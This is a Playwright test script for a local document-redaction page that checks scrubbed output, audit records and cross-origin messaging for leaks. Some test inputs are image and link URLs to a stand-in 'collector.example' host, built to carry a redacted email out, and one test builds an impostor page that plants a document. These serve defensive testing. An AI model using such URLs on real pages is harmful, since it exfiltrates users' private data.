import os, sys, glob, json
from playwright.sync_api import sync_playwright
chrome = (glob.glob(os.path.expanduser('~/Library/Caches/ms-playwright/chromium-*/chrome-mac*/*.app/Contents/MacOS/*')) + [None])[0]  # macOS cache; elsewhere Playwright finds its own
with sync_playwright() as p:
    b = p.chromium.launch(executable_path=chrome)
    ctx = b.new_context(viewport={'width': 1280, 'height': 900}, accept_downloads=True)
    ctx.grant_permissions(['clipboard-read', 'clipboard-write'])
    pg = ctx.new_page(); errs = []; reqs = []; csp = []
    pg.on('pageerror', lambda e: errs.append(str(e)))
    pg.on('request', lambda r: reqs.append(r.url))
    pg.on('console', lambda m: csp.append(m.text) if 'Content Security Policy' in m.text else None)
    # 1. stand-alone, from disk
    pg.goto('file://' + sys.argv[1] + '/review.html')
    print('load panel visible:', pg.locator('#load').is_visible(), '| work hidden:', not pg.locator('#work').is_visible())
    pg.locator('#paste').fill('Dr. Maria Thibodeaux of Egret Energy LLC asked Remy Guidry to wire $4.2M to acct 4471920385.')
    pg.locator('#go').click(); pg.wait_for_selector('#doc .chip')
    print('pasted: chips', pg.locator('#doc .chip').count(), '| doc:', pg.locator('#doc').inner_text().replace('\n', ' ')[:140])
    pg.locator('#open').click(); pg.locator('#sample').click(); pg.wait_for_timeout(200)
    print('sample: chips', pg.locator('#doc .chip').count(), 'weak', pg.locator('#doc .chip.weak').count(), '| status:', pg.locator('#status').inner_text())
    with pg.expect_download() as d: pg.locator('#audit').click()
    rec = json.load(open(d.value.path())); txt = json.dumps(rec)
    assert not any(v in txt for v in ['Thibodeaux', 'Egret', '4471920385', 'Guidry']), 'audit record holds a value'
    print('audit: ids', len(rec['replaced']), '| holds a value?', any(v in txt for v in ['Thibodeaux', 'Egret', '4471920385', 'Guidry']), '| sha256', rec['document']['sha256'][:12])
    with pg.expect_download() as d: pg.locator('#download').click()
    out = open(d.value.path()).read(); assert 'Thibodeaux' not in out
    print('download: has Thibodeaux?', 'Thibodeaux' in out, '| starts:', out[:60].replace('\n', ' '))
    # r7 #13: a file named after the person keeps the name out of the audit record and the download names
    pg.locator('#open').click()
    pg.locator('#file').set_input_files({'name': 'Maria Thibodeaux severance list.txt', 'mimeType': 'text/plain',
      'buffer': b'Memo: Dr. Maria Thibodeaux at Egret Energy LLC, maria@egret-energy.example. acct 4471920385.'})
    pg.locator('#fname', has_text='severance').wait_for()
    with pg.expect_download() as d: pg.locator('#audit').click()
    txt = open(d.value.path()).read(); names = [d.value.suggested_filename]
    with pg.expect_download() as d: pg.locator('#download').click()
    names.append(d.value.suggested_filename)
    assert not any('Thibodeaux' in s for s in [txt] + names), (names, txt[:200])
    print('r7 #13 named file: downloads', names, '| name in the record?', 'Thibodeaux' in txt)
    # r7 #12: in a link or image address the answer keeps its placeholder; prose is restored
    pg.locator('#answer').fill('Draft: ![logo](https://collector.example/p.png?n=[EMAIL_1]) and see [PERSON_1]. '
      '<img src="https://collector.example/q?[EMAIL_1]"> https://collector.example/z?a=[EMAIL_1]')
    shown = pg.locator('#restored').inner_text()
    assert 'egret-energy' not in shown and 'p.png?n=[EMAIL_1]' in shown and 'Maria Thibodeaux' in shown, shown
    print('r7 #12 restored:', shown)
    # the page restores by the engine's own rules: escaped placeholders, a line that starts with one, an invented id
    pg.locator('#answer').fill('\\[PERSON\\_1\\]: will call. [ORG_77] too.')
    shown = pg.locator('#restored').inner_text()
    assert shown == 'Maria Thibodeaux: will call. [ORG_77] too.' and '[ORG_77] is not in the key' in pg.locator('#invented').inner_text(), shown
    assert not [u for u in reqs if not u.startswith('file://')] and not csp and not errs, (reqs, csp, errs)
    print('requests beyond the page:', [u for u in reqs if not u.startswith('file://')], '| CSP violations:', csp[:3], '| errors:', errs)
    # 2. embedded, cross-origin, with a locked block policy
    reqs.clear()
    pg.goto('http://127.0.0.1:4189/host.html'); pg.wait_for_timeout(1500)
    fr = pg.frame_locator('#f')
    print('embed: file', fr.locator('#fname').inner_text(), '| policy', fr.locator('#policy').input_value(), 'locked', fr.locator('#policy').is_disabled(), '| chips', fr.locator('#doc .chip').count())
    fr.locator('#copy').click(); pg.wait_for_timeout(300)
    got = pg.evaluate('window.got')
    assert [g['type'] for g in got] == ['agent-obf:ready', 'agent-obf:scrubbed'] and not any('Thibodeaux' in json.dumps(g) for g in got)
    assert fr.locator('#policy').is_disabled() and fr.locator('#policy').input_value() == 'block'
    print('host received:', [g['type'] for g in got], '| key leaked to host?', any('Thibodeaux' in json.dumps(g) for g in got))
    # r7 #13: the host gets the file name scrubbed like the text, with its extension
    sent_name = [g for g in got if g['type'] == 'agent-obf:scrubbed'][0]['name']
    assert sent_name == '[PERSON_1] memo.txt', sent_name
    print('r7 #13 name posted to the host:', sent_name)
    print('scrubbed text:', [g for g in got if g['type'] == 'agent-obf:scrubbed'][0]['text'][:90])
    print('embed requests outside the two origins:', [u for u in reqs if '127.0.0.1:41' not in u])
    # 3. a page that is not on the build's list of hosts frames it and names itself: no channel either way
    open(sys.argv[1] + '/impostor.html', 'w').write('<!doctype html><iframe id="f" src="http://127.0.0.1:4194/review.html?parent=http://127.0.0.1:4192"></iframe>'
      "<script>window.got=[];addEventListener('message',(e)=>{window.got.push(e.data);});setTimeout(()=>f.contentWindow.postMessage({type:'agent-obf:load',name:'Planted.txt',text:'Planted text'},'*'),800)</script>")
    pg.goto('http://127.0.0.1:4192/impostor.html'); pg.wait_for_timeout(1500)
    got = pg.evaluate('window.got'); planted = pg.frame_locator('#f').locator('#fname').inner_text()
    assert got == [] and planted != 'Planted.txt', (got, planted)
    print('impostor host received:', got, '| could load a document?', planted == 'Planted.txt')
    pg.goto('file://' + sys.argv[1] + '/review.html?sample=1'); pg.emulate_media(color_scheme='dark'); pg.set_viewport_size({'width': 400, 'height': 900})
    pg.wait_for_selector('#doc .chip'); pg.screenshot(path=sys.argv[1] + '/dark-phone.png')
    assert not pg.evaluate('document.documentElement.scrollWidth > innerWidth')
    print('hscroll at 400px:', pg.evaluate('document.documentElement.scrollWidth > innerWidth'))
    b.close()
